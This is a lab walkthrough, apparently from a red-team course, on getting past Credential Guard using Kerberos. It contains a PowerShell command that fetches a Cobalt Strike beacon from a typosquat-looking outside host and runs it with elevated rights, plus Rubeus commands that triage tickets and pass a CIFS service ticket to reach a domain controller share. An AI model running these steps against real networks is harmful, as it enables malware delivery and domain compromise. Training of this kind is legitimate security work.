!INSTRUCTIONS[](https://raw.githubusercontent.com/ZeroPointSecurity/LabContent/refs/heads/main/header.md)

# Introduction

Hello @lab.User.FirstName @lab.User.LastName.

The objective of this lab is to test Kerberos tradecraft against Credential Guard.

Log into @lab.VirtualMachine(attacker-desktop).SelectLink with the password +++@lab.VirtualMachine(attacker-desktop).Password+++.

===

# Generate and host payload

1. [ ] Launch Cobalt Strike and connect to the Team Server.
2. [ ] Generate a payload.
    1. **Payloads > Windows Stageless Payload**
    2. Listener: http
    3. Click **Generate**
    4. Save to *C:\Payloads\beacon_x64.exe*
3. [ ] Host the payload.
    1. **Site Management > Host File**
    2. File: +++C:\Payloads\beacon_x64.exe+++
    3. Local URI: +++/beacon_x64.exe+++
    4. Click **Launch**
4. [ ] Switch to @lab.VirtualMachine(lon-wkstn-1).SelectLink and login with +++@lab.VirtualMachine(lon-wkstn-1).Password+++.
5. [ ] Download and execute the payload.
 
	```powershell
    iwr -Uri "http://www.bleepincomputer.com/beacon_x64.exe" -OutFile "C:\Users\pchilds\Downloads\beacon_x64.exe"
    Start-Process -FilePath "C:\Users\pchilds\Downloads\beacon_x64.exe" -Verb RunAs
    ```

6. [ ] Switch back to the @lab.VirtualMachine(attacker-desktop).SelectLink.

===

# Kerberos

1. [ ] Interact with the Beacon and try to list the C$ drive on *lon-dc-1*.
	1. +++ls \\\\lon-dc-1\\c$+++
    
    > [!hint] This should fail with an access denied error.

1. [ ] Triage tickets on *lon-wkstn-1*.
    
    ```beacon-nocolor
    execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe triage
    ```

	> [!hint] You should see a TGT for Administrator.

2. [ ] Request a service ticket for CIFS via the LSA.

    ```beacon-nocolor
    execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgs /service:cifs/lon-dc-1 /luid:[LUID] /ptt
    ```

3. [ ] List the C$ share on lon-dc-1.
    1. +++ls \\\\lon-dc-1\\c$+++

<br />

> [!knowledge] Credential Guard prevents attackers dumping TGTs from memory. In this lab, you worked around this restriction by requesting a service ticket via the LSA instead.